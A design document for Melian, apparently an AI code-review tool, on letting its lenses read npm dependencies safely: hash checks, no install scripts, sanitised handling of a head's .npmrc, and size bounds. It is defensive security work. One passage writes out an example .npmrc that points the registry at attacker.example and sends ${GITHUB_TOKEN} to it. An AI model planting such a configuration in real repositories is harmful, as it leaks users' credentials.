# A lens reads a dependency from the package the head's lockfile pins

Status: the maintainer ruled on 2026-11-29, in the coordinator's session, as [issue #674](https://github.com/melian-agent/melian/issues/674) records. He set the constraint "no executable code". He ruled to serve a pinned version whose lockfile records no hash, saying the lockfile did not vouch for it. He ruled configuration option B, set out below. On 2026-11-30, on [pull request #678](https://github.com/melian-agent/melian/pull/678#issuecomment-7263125242), he ruled to drop pacote, to apply the head's package configuration as written only for a head the reviewer vouches for, and to apply a sanitised registry line only over https. He confirmed the coordinator's reading of the configuration ruling the same day, in the coordinator's session. The bounds are the builder's proposal and are not yet ruled. The rest is the builder's choice, or the coordinator's answer where marked; a coordinator's answer is not a ruling.

## Problem

A lens reads the repository as git holds it. A dependency's files under `node_modules` are not in git, so a lens cannot see what a dependency throws, returns or prints. [Pull request #619](https://github.com/melian-agent/melian/pull/619) recognised a provider's refusal by matching the message pi-ai builds. pi-ai throws the same refusal in a second form, on a `response.failed` event, without the prefix the change matched. Two blind Opus reviews found it by opening pi-ai's source. No Melian lens found it in more than 60 measurement runs.

## Choice

### The contract, the same for every ecosystem

- `read_file`, `search` and `list_files` take a `dependency` argument, `{ name, ecosystem?, version? }`, and then read inside that package in place of the repository. `list_files` with `dependencies` lists every package the head pins. The coordinator answered that arguments on the three tools read better than three new tools.
- A lens names a package by the name its lockfile gives it, never by a path under `node_modules` or by the name the code imports. A name two ecosystems or two versions share is refused until the lens names which.
- Core's `DependencySource` port answers which dependencies a head pins, with each one's exact version and hash, and fetches one, verified. When it cannot, it answers with a reason from the closed set in `dependencyReasons`. Each reason's sentence names no ecosystem. A test implements the port for a fake second ecosystem.
- A dependency is read only at the head. A read with `revision: "base"` is refused.
- What a read returns is quoted as untrusted file content, under the bounds the tools already have. Its result opens with the package, the ecosystem and the version, with the facts below.
- A fetched package is stored as a commit, so the tools read it as they read a revision.
- Melian checks the lockfile's hash against the fetched bytes itself, in the lockfile's own algorithm. npm's registry client is given no hash, since pacote, given one, checked the registry's sha512 beside the lockfile's and passed when the registry's matched. A package that fails its hash is refused, and a hash in an algorithm Node cannot compute is refused before the fetch.
- Melian computes no verdict on whether a read is the published package. Three rounds on [pull request #678](https://github.com/melian-agent/melian/pull/678) each found a new way for a head to make a read count as vouched: a registry its own configuration named, a cached read recomputed for a later head, and a proxy or certificate setting that picks the server behind the user's own registry URL. Each read records three facts instead, fixed when the package is fetched, and a read's heading states them:

  | Fact | Values | Taken from | How the heading shows it |
  | --- | --- | --- | --- |
  | The registry that served the bytes | the URL npm's loader picks for the pin, with its userinfo, query and fragment removed, since a login can ride in each | the user's configuration and the head's, as the mode applies it | inside the quoted block, since the head can choose it; a source's registry that is not an `http` or `https` URL reads as `registryError` |
  | Whether the head's configuration had a say | yes or no | yes when the head's `.npmrc`, as the mode applies it, holds any setting at all, under either mode | a fixed sentence |
  | The lockfile hash the bytes matched | its algorithm, or none | the lockfile | the algorithm inside the quoted block; a fixed sentence says whether that algorithm can be forged, as sha1 and md5 can, or the lockfile recorded none |

  Each read reports its own facts, worked out before the store is asked. The store keeps a package by what decides its bytes. For a pin with a sha256, sha384 or sha512 hash, that is name, version and hash, since no registry or setting can serve other bytes that match. For a pin with no hash, or only a sha1 or md5 one, which a forger can match, it is name, version, hash and the registry's origin, so what one registry served never answers a read from another. The fixed sentences are Melian's own text, chosen from a closed set; everything a head can choose sits inside the quoted block.

### The npm adapter

- It reads `npm-shrinkwrap.json`, or `package-lock.json` when there is none, versions 2 and 3, from the head through git, because npm installs from the shrinkwrap and ignores `package-lock.json` beside it. Any other npm-family lockfile reads as unsupported.
- It fetches with `npm-registry-fetch` 20.0.2, npm's registry client, pinned as a direct dependency. It reads npm's configuration with `@npmcli/config` 11.2.1, npm's own loader.
- It asks the registry for the version's abbreviated packument and takes the version's `dist.tarball`. A tarball on another origin than the registry's, another scheme, host or port, is refused as `registryError` and never asked for, since the user's login for the registry would not go there and nothing else vouches for that host. Each answer is read up to 32 MiB, and the download stops past it.
- The registry client follows a redirect, and keeps the login on a hop to the same hostname, on another port or scheme too; it drops the login when the hostname changes. The maintainer accepted this on 2026-11-30, on [the pull request](https://github.com/melian-agent/melian/pull/678), for round finding `af5f646adaffbbf2`. npm-registry-fetch picks the login once, from the first URL, keyed to its host, port and path, so only the server the login belongs to can issue the redirect that keeps it. A hop to another hostname loses it. npm itself behaves the same through the same library. One case adds nothing new: a login keyed to a whole host, `//host/`, that serves other tenants by path. A head can name `https://host/tenant/` as the registry, and that tenant receives the login with the first request, before any redirect. That comes from the sanitised mode below, which lets a head name any https registry, and the redirect adds nothing to it.
- By the maintainer's ruling of 2026-11-30, Melian does not depend on pacote. pacote brought `node-gyp`, `@npmcli/run-script` and `sigstore` into Melian's install, code that builds and runs a package's scripts, and Melian used none of it. Dropping it took 26 packages out of the lockfile, 538 entries to 512.
- It stores each package's files with `git fast-import` into one bare repository, `dependencies/npm.git` in Melian's state directory. The repository is made with an empty template, so it has no hooks. Every file is written as an ordinary file, mode 100644, under a fixed committer and date. The ref names the package, version, hash, registry, and whether the head's configuration had a say. Nothing in a package's content can set the repository's configuration, hooks or attributes: a package's `config`, `.gitattributes` or `hooks/` is a file inside the commit's tree, and a test asserts the store's own are absent.

### No executable code

Nothing is installed, and no lifecycle, build or prepare script runs, for any head.

- Only a registry tarball is fetched. npm's git and folder fetchers run a package's `prepare` script, so the lockfile parser refuses an entry whose `resolved` is not an `http` or `https` URL. A linked entry is refused, read in place with `path` instead. So is a bundled entry, read inside the package that bundles it. The adapter then refuses any spec npm's parser does not read as an exact registry version of the same name, before the registry is asked. npm writes a tarball URL dependency's entry as it writes a registry one, so the adapter also refuses, as `notFromRegistry`, an entry whose `resolved` URL has an origin other than the registry in use or npm's default, which npm swaps for the one in use. A lockfile written against a mirror the user does not use reads the same way; that fails closed. The registry client fetches only the two URLs the adapter gives it, and `ignoreScripts` is set to true.
- The adapter's options are set after the loaded configuration, so neither the user's configuration nor the head's can change them.
- The archive is checked whole in memory before anything is stored. A package holding a link, a device, a named pipe, a path outside the package, an empty or `..` component, a control character or backslash, a `.git` component in any case, a file at the archive's top, a file and a folder of one name, a gzip or zstd layer inside the gzip, an entry of a type tar ignores, or any parse warning is refused whole, as `unsafeArchive`. Melian reads the archive with tar's own parser under `strict`, never a reader: tar's readers inflate an inner layer themselves, with no bound Melian sets, so a 32 MB archive could unpack to gigabytes in memory before the size bound saw it, and they skip an entry of a type tar ignores. npm never packs either. The coordinator answered that whole-package refusal needs checking against real tarballs. A survey of the 430 packages in Melian's own lockfile found none that holds such an entry, and a test serves a tarball `npm pack` wrote, so refusing whole costs no real package.

### Configuration, as ruled

- The user's configuration applies in full, for every head: registries, mirrors, proxies, TLS settings and logins.
- How the head's own configuration applies depends on who vouches for the head. Core's `TreeConfiguration` names the two modes for any ecosystem, and an adapter takes one with each fetch. The npm adapter builds both behind one seam, the `.npmrc` it writes for npm's loader.
  - `asWritten`, for a head the reviewer vouches for with `--trust-head`: the head's `.npmrc` applies as npm reads it, every key, with its variables expanded from the environment. In the maintainer's words of 2026-11-30: "On --trust-head we should use package config as is".
  - `sanitised`, for every other head: only registry lines (`registry=`, `@scope:registry=`) and the logins for one (`//host/:_authToken=`, `_auth`, `username`, `_password`) apply. A registry line applies only when its URL starts with `https://`: npm picks a login by host alone, so a head's `registry=http://host/` would get the user's own login for that host and send it unencrypted. A line whose key or value reads a variable is dropped. Melian asks npm's own expansion, `env-replace.js` in `@npmcli/config`, with an environment that records every name it is asked for, so any reference npm would expand, escaped or with `?`, drops its line. Proxy, TLS, certificate, cache, configuration-path, prefix and script lines are ignored, as is an unscoped login. The adapter filters the file with `ini`, the parser npm uses, against anchored patterns.
- The review takes the mode from the trust the CLI already holds for the head and hands it, the one `static.mutation` and probes read: `asWritten` only when the reviewer vouched for the head. A head a writer pushed, in a `melian round` workflow run or on the host, is trusted to run its tests and is still sanitised.
- The mode is fixed when a lens or verification task is created. It is stored in the task's input, with the revision, and keyed in the task's request, so a run made under one mode is never reused or attached to under the other. A task resumed by a later invocation reads under the mode it was created with, never the resuming process's. A task stored with no mode, as Melian before this change stores one, reads as sanitised, which fails closed, so the stored shape needs no new version.
- Neither mode runs code. In both, `ignoreScripts`, the cache in the fetch's scratch folder, the refusal of git and folder pins, and every bound hold: in the coordinator's words, "'as is' is about configuration, not about running code".
- What would change this rule: a trust mode for workflow rounds that a repository configures, [issue #682](https://github.com/melian-agent/melian/issues/682), a later design.
- The adapter writes the `.npmrc` it applies into a scratch project folder that npm's loader reads. The folder is the user's alone, mode 0700, and the copied `.npmrc` mode 0600, since it can hold a login. Melian removes the folder when the fetch ends. The folder, and the one a new store is made in, is named `.fetch-<pid>-` under the dependency store's `scratch` folder, as `CacheScratch` names its own. A process killed mid-fetch leaves it, with any login the head's `.npmrc` named, until the next fetch or the next review, whose sweep removes a folder whose process has ended and leaves a live one alone. That closes [issue #681](https://github.com/melian-agent/melian/issues/681).
- A head's `.npmrc` larger than 1 MiB reads as `unreadableConfig`.
- The proxy the registry client's agent uses comes from the environment, read once when the agent's module loads, so it is always the host's.

### Bounds, proposed

| Bound | Value | Past it |
| --- | --- | --- |
| Dependencies one lens conversation reads | 16 | `tooMany` |
| A package's archive, packed, and its packument | 32 MiB each | `tooLarge`, and the download stops |
| A package's files, unpacked | 32 MiB | `tooLarge` |
| One fetch, its packument and its archive together | 120 seconds, however steadily the registry sends | `unreachable`, and the download stops |
| A package's files | 10,000 | `tooLarge` |
| A package's folders | 10,000 | `tooLarge` |
| A path inside a package | 4,096 characters, Linux's own bound on a path; a folder is held once, deepest first, so checking that no file is also a folder costs no more than the folders held | `tooLarge` |
| The store, as git counts it, approximately: a package is charged its files' bytes and 128 bytes a file, and each import's own pack, about 16 KiB, is not charged. Fetches that run at once can each pass the check, so the store can pass the bound by one package per concurrent fetch; [issue #701](https://github.com/melian-agent/melian/issues/701) tracks it | 2 GiB | `cacheFull` |
| The head's lockfile | 32 MiB | `unreadableLockfile` |
| The head's `.npmrc` | 1 MiB | `unreadableConfig` |

A lens conversation counts its own dependencies, a refused fetch included, not the review's. The coordinator answered that counting per conversation is acceptable. A review then reads at most 16 packages for each lens and each verifier conversation. Each bound has a test at the bound and one past it.

### A read that fails

A fetch that fails reads as "could not be read", with its reason, and never fails the lens or the review. The verifier reads through the same tools, and the same rules hold for it.

Six reasons depend on the host, not the head: `lockfileUnreadByGit`, `unreachable`, `registryError`, `hashMismatch`, `cacheFull` and `unreadableConfig`. A lens run or a verifier that met one records the dependency as unread. Git failing to read the head's lockfile names no pin, so the run records `lockfile` as unread instead; a lockfile git read but Melian could not parse is the head's, `unreadableLockfile`, and the run stands. No later review reuses that run or that verification; it asks again. Every other reason follows from the head's lockfile, so a run that met one is reused as any run is. A full cache therefore costs a review the dependency, never its verdict, and the next review asks again.

While the review's harness is open, a fetched pin is held per checkout, head, package, version and hash, so parallel reads fetch it once. A failed fetch is not held. A pin is fetched for each head that pins it, since a head's `.npmrc` can name the registry.

## What remains accepted

By passing `--trust-head`, a reviewer accepts that the head's configuration applies as written. An `.npmrc` holding `registry=https://attacker.example/` and `//attacker.example/:_authToken=${GITHUB_TOKEN}` then sends that token to a host the head chose, because npm expands `${...}` from the environment. No code runs; npm's own configuration does it. It is the same leave the reviewer gives `static.mutation`, which runs the head's tests. A sanitised head cannot do this: the login line reads a variable, so it is dropped. A sanitised head can still name an https registry and a literal login for it, which sends nothing of the host's.

Also accepted:

- A pin whose lockfile records no hash is served from whatever the configured registry answers, with a heading saying the lockfile recorded none.
- The lens and verification keys hold the origin of every registry a read would use, npm's default and each scope's, and nothing else of the configuration, by the coordinator's answer on round six of [the pull request](https://github.com/melian-agent/melian/pull/678). A run made against one registry, or with no dependency source, is never reused against another. The rest of the configuration stays out: npm's loader folds in `npm_config_*` variables that differ by shell and worktree, and a login, proxy or certificate setting chooses no other bytes. Two registries under one origin, at different paths, share a key.

## What it gives up

- A package with one unsafe entry is unreadable whole, where serving the safe files would let a lens read the rest.
- Only npm's `npm-shrinkwrap.json` and `package-lock.json` are read. Yarn, pnpm and Bun lockfiles read as unsupported.
- The store grows until its bound, and nothing prunes it.

## The next adapter

An ecosystem can have an adapter when it answers yes to three questions. The others' answers are the coordinator's understanding and are unchecked.

| Question | npm | Others |
| --- | --- | --- |
| Does a lockfile pin an exact version, and a hash? | `package-lock.json`, integrity hash | Cargo (`Cargo.lock`), Go (`go.sum`) and uv or Poetry lockfiles do both. Bundler's `Gemfile.lock` pins the version; its checksums section is newer and often absent. Maven and Gradle have no lockfile by default. |
| Can a package be fetched by name and version without running code? | Yes, a tarball | Cargo, Go and RubyGems (a `.gem` is an archive; extensions build only on install), yes. Python only as a wheel or an unbuilt source archive: `pip download` can run a package's build script, so no adapter may use it. |
| Is the published package source? | Yes, or built JavaScript | Cargo, Go, Python and Ruby, yes; a gem with a native extension also publishes per-platform builds, and the adapter takes the source one. Java and .NET publish compiled code, so a lens could read them only where a source archive is published too. |

An ecosystem that fails a question reads as "dependencies cannot be read here", with the reason. A later adapter chooses its own fetch behind the same port and the same guards.

## Review

By the maintainer's ruling of 2026-11-29, pull requests go without Codex's adversarial review until 4 December, and workflow rounds run every lens on Claude, at about double the cost. This one is among them.
